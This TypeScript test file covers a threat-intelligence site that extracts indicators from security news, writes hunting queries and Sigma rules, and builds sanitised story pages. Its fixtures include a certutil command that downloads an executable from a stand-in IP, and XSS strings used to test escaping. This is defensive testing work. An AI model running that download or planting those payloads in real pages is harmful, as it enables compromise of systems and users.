import assert from 'node:assert/strict'
import { test } from 'node:test'
import { parse, parseAllDocuments } from 'yaml'
import { compileRule } from '../src/engine/sigma.ts'
import { writeNames } from '../src/engine/names.ts'
import { LANGUAGES, type Language } from '../src/engine/hunt.ts'
import { Extractor } from '../src/engine/extract.ts'
import { checksIn, cluesIn, kindOfClue } from '../src/pipeline/clues.ts'
import type { PublicRule } from '../src/pipeline/corpus.ts'
import { loadHunts } from '../src/pipeline/knowledge.ts'
import { loadStarts, productsIn, RuleFinder, startsFor } from '../src/pipeline/starts.ts'
import type { Sighting } from '../src/pipeline/signs.ts'
import type { News, Ranked, Story } from '../src/pipeline/stories.ts'
import type { Dossier } from '../src/site/dossier.ts'
import { buildStories, microsoftFile, offers, storyNotes, storyPages, type StoryData } from '../src/site/story.ts'
import { leadOf, select, todayPages } from '../src/site/today.ts'

const TODAY = '2026-12-28'
const story = (change: Partial<Story>): Story => ({
  url: 'https://example.net/a', source: 'a', sourceName: 'A', title: 'A post', published: TODAY, added: TODAY, summary: '', cves: [], exploited: [], ...change,
})
const news = (stories: Story[]): News => ({ updated: TODAY, catalog: TODAY, exploited: [], stories })
const rule = (change: Partial<PublicRule>): PublicRule => ({ source: 'Sigma', title: 'Rule', url: `https://github.com/x/${change.title ?? 'rule'}`, hunt: false, area: 'Other', cves: [], words: '', ...change })
const sighting = (change: Partial<Sighting>): Sighting => ({ id: 's', url: 'https://example.net/a', source: 'a', sourceName: 'A', title: 'A post', published: TODAY, cves: [], techniques: [], signs: {}, ...change })
const attack = { version: '18', tactics: [], techniques: {} } as unknown as StoryData['attack']
const data = async (stories: Story[], change: Partial<StoryData> = {}): Promise<StoryData> => ({
  news: news(stories), reports: [], commandsOf: () => [], dossiers: new Map(), named: new Map(), entries: [], attack, catalogue: [], starts: await loadStarts(), guides: await loadHunts(), queries: {}, rules: [], normal: 0, ...change,
})
const dossier = (item: Sighting): [string, Dossier] => [item.id, { hunts: [], sighting: item, about: { title: item.title, url: item.url, source: item.sourceName, date: item.published }, top: '', bottom: '', notes: '' }]
const today = (own: StoryData): string => todayPages({ news: own.news, reports: [], commandsOf: () => [], fresh: [], named: own.named, sightings: [], attack, url: 'https://example.org', hunts: 1, missed: 1, book: buildStories(own) })[0]!.body

test('a name in code type is a file, a package, a web path or a user agent', () => {
  const cases: [string, ReturnType<typeof kindOfClue>][] = [
    ['C:\\ProgramData\\Intel\\ccv.exe', ['file', 'C:\\ProgramData\\Intel\\ccv.exe']], ['/etc/systemd/system/upd.service', ['file', '/etc/systemd/system/upd.service']], ['wx.ps1', ['file', 'wx.ps1']],
    ['pymilvus@3.0.6', ['package', 'pymilvus@3.0.6']], ['@ironwallet/mcp-server@1.3.0', ['package', '@ironwallet/mcp-server@1.3.0']],
    ['POST /api/tickets/export', ['web', '/api/tickets/export']], ['Halo2Shell/1.0', ['agent', 'Halo2Shell/1.0']],
  ]
  for (const [raw, expected] of cases) assert.deepEqual(kindOfClue(raw), expected, raw)
  for (const raw of ['python-requests/2.28.1', 'Mozilla/5.0', 'explorer.exe', 'index.js', 'ntfy.sh', 'pip/24.0', 'a.exe and b.exe', 'actions/cache@v3', 'https://example.net/a.exe', '/etc/passwd', 'true', 'C:\\Windows\\System32']) {
    const found = kindOfClue(raw)
    assert.equal(found, null, raw)
  }
})

test('advice to the reader gives no names, and a path replaces its last part', () => {
  assert.deepEqual(cluesIn([
    { text: 'bad.dll', form: 'inline', heading: 'Execution' }, { text: 'C:\\Users\\Public\\bad.dll', form: 'inline', heading: 'Execution' },
    { text: 'fixer.ps1', form: 'inline', heading: 'Mitigation' }, { text: 'It starts padcal.exe and then exits.', form: 'prose', heading: '' },
  ]), { file: ['C:\\Users\\Public\\bad.dll', 'padcal.exe'] })
})

test('what readers run to see whether they were hit is a check, and no attacker command', () => {
  const blocks = [{ text: "grep -rn 'left-pad@9' package-lock.json\nrm -rf node_modules\nnpm install left-pad\npython3\nfind . -type l | while read -r l; do", form: 'code' as const, heading: 'Am I affected?' }, { text: 'certutil.exe -urlcache -f http://203.0.113.7/a.exe a.exe', form: 'code' as const, heading: 'Discovery' }]
  assert.deepEqual(checksIn(blocks), ["grep -rn 'left-pad@9' package-lock.json"])
  assert.deepEqual(new Extractor(['grep', 'certutil.exe', 'npm', 'rm']).extract(blocks).map(item => item.raw), ['certutil.exe -urlcache -f http://203.0.113.7/a.exe a.exe'])
})

test('names become a query in four languages, and the Sigma rules are valid', () => {
  const clues = { file: ['C:\\Users\\Public\\it\'s.exe'], package: ['pymilvus@3.0.6'], web: ['/api/tickets?all=true'], agent: ['Halo2Shell/1.0'] }
  const about = { title: 'A "quoted" title', url: 'https://example.net/a', source: 'A', date: TODAY }
  for (const language of Object.keys(LANGUAGES) as Language[]) {
    const text = writeNames(language, clues, about).toLowerCase()
    for (const part of ["it's.exe", 'pymilvus==3.0.6', '/api/tickets', 'halo2shell/1.0']) assert.ok(text.replaceAll("''", "'").includes(part), `${language}: ${part}`)
    assert.ok(!text.includes('all=true'))
  }
  assert.equal(writeNames('kql', {}, about), '')
  const documents = parseAllDocuments(writeNames('sigma', clues, about))
  assert.equal(documents.length, 4)
  for (const document of documents) assert.equal(document.errors.length, 0)
  assert.ok(compileRule(parse(writeNames('sigma', { file: ['a\\wx.ps1'] }, about).split('\n---\n')[0]!.replace('logsource:', 'logsource:\n    product: windows')), 'rules/test.yml'))
})

test('a public rule fits by flaw, by malware and by product, and never by an ordinary word', () => {
  const finder = new RuleFinder([rule({ title: 'PaperCut MF Exploitation' }), rule({ title: 'NemesIIS exploitation', cves: ['CVE-2026-1'] }), rule({ title: 'SharePoint Ticket Renamed' }), rule({ title: 'PaperCut - Connector health' }), rule({ title: 'Rekoobe Backdoor' })])
  const find = (title: string, cves: string[] = [], names: string[] = []) => finder.find([{ title, cves }], names).map(({ rule: one, why }) => `${one.title}|${why}`)
  assert.deepEqual(find('PaperCut Ships Urgent Patches'), ['PaperCut MF Exploitation|About PaperCut'])
  assert.deepEqual(find('A flaw', ['CVE-2026-1']), ['NemesIIS exploitation|Names CVE-2026-1'])
  assert.deepEqual(find('Attackers Abuse Ticket System', [], ['Rekoobe']), ['Rekoobe Backdoor|About Rekoobe'])
  assert.deepEqual(productsIn('CISA Warns GitHub Users About vCenter and QEMU Flaws'), ['vCenter', 'QEMU'])
})

test('starting points name guides that exist, and fit the kind of attack', async () => {
  const [starts, guides] = await Promise.all([loadStarts(), loadHunts()])
  for (const start of starts) {
    assert.doesNotThrow(() => new RegExp(`${start.match}${start.not ?? ''}`, 'i'), start.id)
    assert.ok(start.look.length >= 4 && start.logs.length >= 3 && start.why, start.id)
    for (const id of start.guides ?? []) assert.ok(guides[id], `${start.id}: ${id}`)
  }
  const of = (title: string, kind: Ranked['kind'] = 'flaw') => startsFor({ title, summary: '', kind, useful: true }, starts).map(start => start.id)
  assert.equal(of('SonicWall SMA 1000 Flaw Exploited')[0], 'edge')
  assert.equal(of('16 Compromised PyPI Packages Steal Credentials')[0], 'packages')
  assert.deepEqual(of('Hackers arrested after ransomware attack', 'law'), [])
})

test('the lead is fresh and can be acted on, and an older story gets the place only on a quiet day', async () => {
  const old = story({ url: 'https://example.net/old', source: 'b', title: 'Attackers exploit SonicWall appliances', published: '2026-12-23', summary: 'Actively exploited.', cves: ['CVE-2026-1'], exploited: ['CVE-2026-1'] })
  const fresh = story({ url: 'https://example.net/new', title: 'Zero-day in PaperCut exploited', published: '2026-12-27', cves: ['CVE-2026-2'] })
  const opinion = story({ url: 'https://example.net/talk', source: 'c', title: 'Why budgets matter' })
  const lead = async (stories: Story[]) => { const own = await data(stories); return select({ ...own, book: buildStories(own) }).lead?.url }
  assert.equal(await lead([old, fresh, opinion]), fresh.url)
  assert.equal(await lead([old, opinion]), old.url)
  assert.equal(await lead([opinion]), undefined)
  assert.equal(leadOf([], TODAY, () => undefined), undefined)
})

test('each story opens a page here, with its article, names, addresses, queries and a place to start', async () => {
  const one = story({ title: 'PaperCut flaw exploited in the wild', summary: 'Attackers run code.', cves: ['CVE-2026-2'] })
  const two = story({ url: 'https://example.org/b', source: 'b', sourceName: 'B', title: 'CVE-2026-2 under attack', published: '2026-12-27', cves: ['CVE-2026-2'] })
  const microsoft = rule({ source: 'Microsoft', title: 'PaperCut child process', file: 'x.yaml' })
  const own = await data([one, two], { catalogue: [microsoft], dossiers: new Map([dossier(sighting({ clues: { file: ['pc-drop.exe'] }, signs: { ip: ['203[.]0[.]114[.]9'] } }))]) })
  const book = buildStories(own)
  assert.equal(book.items.length, 1)
  assert.equal(book.of.get(one.url), book.of.get(two.url))
  const pages = storyPages(book, own)
  const main = pages.find(page => !page.redirect)!
  assert.equal(pages.filter(page => page.redirect === main.path).length, 1, 'the other article forwards')
  for (const part of ['https://example.net/a', 'https://example.org/b', 'pc-drop.exe', '203[.]0[.]114[.]9', 'PaperCut child process', `data-kql="${microsoftFile(microsoft)}"`, 'DeviceTvmSoftwareVulnerabilities', 'id="start"']) assert.ok(main.body.includes(part), part)
  assert.deepEqual(offers(book.items[0]!).map(offer => offer.href), ['signs', 'names', 'rules', 'start'])
  for (const { href } of offers(book.items[0]!)) assert.ok(main.body.includes(`id="${href}"`), href)
  const notes = storyNotes(book.items[0]!, own, new Map([[microsoftFile(microsoft), 'DeviceProcessEvents | take 1']]))
  for (const part of ['pc-drop.exe', 'DeviceProcessEvents | take 1', 'Look for:']) assert.ok(notes.includes(part), part)
  const html = today(own)
  assert.ok(html.includes(`<a href="{root}${main.path}">`), 'Today links to the page and not to the publisher')
})

test('a story with nothing to search for says so and stays out of search engines', async () => {
  const own = await data([story({ title: 'How to choose a vendor' })])
  const [page] = storyPages(buildStories(own), own)
  assert.match(page!.body, /names nothing that a log would show/)
  assert.equal(page!.quiet, true)
})

test('a hostile feed cannot place markup or a script link on a story page', async () => {
  const bad = '<img src=x onerror=alert(1)>"\''
  const own = await data([story({ url: 'javascript:alert(1)', title: `PaperCut ${bad}`, sourceName: bad, summary: `exploited ${bad}` }), story({ url: 'https://example.net/twin', title: `PaperCut ${bad}` })], {
    catalogue: [rule({ title: `PaperCut ${bad}`, url: 'javascript:alert(2)' })], dossiers: new Map([dossier(sighting({ url: 'javascript:alert(1)', title: bad, clues: { file: [bad] }, signs: { domain: [bad] } }))]),
  })
  const book = buildStories(own)
  const pages = storyPages(book, own)
  for (const page of pages) { assert.doesNotMatch(page.body, /<img|href="javascript:/); assert.match(page.path, /^news\/[\w~-]+\/$/) }
  assert.equal(new Set(pages.map(page => page.path)).size, pages.length)
  assert.doesNotMatch(today(own), /<img|href="javascript:/)
})
